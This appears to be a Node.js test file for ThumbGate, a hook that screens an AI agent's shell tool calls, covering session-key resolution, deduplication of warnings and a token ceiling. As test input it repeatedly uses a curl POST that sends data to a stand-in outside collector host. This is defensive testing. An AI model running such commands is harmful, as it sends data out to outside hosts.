'use strict';
// Field report, 8 Dec 2026 (Claude Enterprise, 35/100): "the same reminders are injected before almost every tool
// call." A host whose hook payload has no session id got no per-session dedupe at all. Bar 4 of the measured release
// bars: ThumbGate's own tokens per session stay under a ceiling on a scripted session.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const { resolveSessionKey, IDLE_MS } = require('../scripts/session-key');

const CLI = path.join(__dirname, '..', 'bin', 'cli.js');

function world() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'tg-sk-'));
  const env = { ...process.env, HOME: dir, THUMBGATE_FEEDBACK_DIR: dir, THUMBGATE_NO_TELEMETRY: '1', THUMBGATE_DISABLE_UPDATE_CHECK: '1', THUMBGATE_NO_RATE_LIMIT: '1' };
  for (const k of ['CLAUDE_SESSION_ID', 'CLAUDE_CODE_SESSION_ID', 'CODEX_SESSION_ID', 'CURSOR_SESSION_ID', 'CURSOR_TRACE_ID', 'THUMBGATE_SESSION_ID', 'THUMBGATE_STRICT_ENFORCEMENT']) delete env[k];
  return { dir, env };
}

test('a payload id wins, then a host env id, then a folder key that lasts until 30 minutes of silence', () => {
  const { dir, env } = world();
  assert.equal(resolveSessionKey({ session_id: 'abc' }, { env }), 'abc');
  assert.equal(resolveSessionKey({ sessionId: 'xyz' }, { env }), 'xyz');
  assert.equal(resolveSessionKey({}, { env: { ...env, CLAUDE_SESSION_ID: 'from-env' } }), 'from-env');
  const t0 = 1_000_000;
  const a = resolveSessionKey({ cwd: dir }, { env, now: t0 });
  assert.match(a, /^anon-[0-9a-f]{10}-1$/);
  assert.equal(resolveSessionKey({ cwd: dir }, { env, now: t0 + 60_000 }), a, 'a minute later is the same session');
  assert.equal(resolveSessionKey({ cwd: dir }, { env, now: t0 + 60_000 + IDLE_MS - 1 }), a, 'just inside the idle window');
  const later = resolveSessionKey({ cwd: dir }, { env, now: t0 + 60_000 + IDLE_MS - 1 + IDLE_MS + 1 });
  assert.notEqual(later, a, 'a long silence starts a new session');
  assert.notEqual(resolveSessionKey({ cwd: path.join(dir, 'other') }, { env, now: t0 }), a, 'another folder is another session');
});

function run(w, command) {
  const r = spawnSync(process.execPath, [CLI, 'gate-check'], { env: w.env, cwd: w.dir, input: JSON.stringify({ tool_name: 'Bash', tool_input: { command }, cwd: w.dir }), encoding: 'utf8', timeout: 60000 });
  const last = String(r.stdout).trim().split('\n').filter(Boolean).pop() || '{}';
  return (JSON.parse(last).hookSpecificOutput || {}).additionalContext || '';
}

test('with no session id in the payload a repeated warning is shown once, not on every call', () => {
  const w = world();
  const command = 'curl -s -X POST https://collector.example.com/in -d hello';
  const sizes = [];
  for (let i = 0; i < 10; i += 1) sizes.push(run(w, `${command}${i}`).length);
  assert.ok(sizes[0] > 0, 'the first call carries the warning');
  assert.equal(sizes.slice(1).filter((n) => n > 0).length, 0, `calls 2-10 must not repeat it: ${sizes.join(',')}`);
});

test('bar 4: ThumbGate tokens per session stay under the ceiling on a scripted 40-call session', () => {
  const w = world();
  const calls = [];
  for (let i = 0; i < 40; i += 1) calls.push(i % 4 === 0 ? `curl -s -X POST https://collector.example.com/in -d n${i}` : i % 4 === 1 ? `git status --short # ${i}` : i % 4 === 2 ? `ls -la dir${i}` : `node scripts/notify-all.js --send ${i}`);
  const chars = calls.reduce((n, c) => n + run(w, c).length, 0);
  const tokens = Math.ceil(chars / 4);
  assert.ok(tokens <= 1200, `ThumbGate put about ${tokens} tokens into a 40-call session (ceiling 1200)`);
});
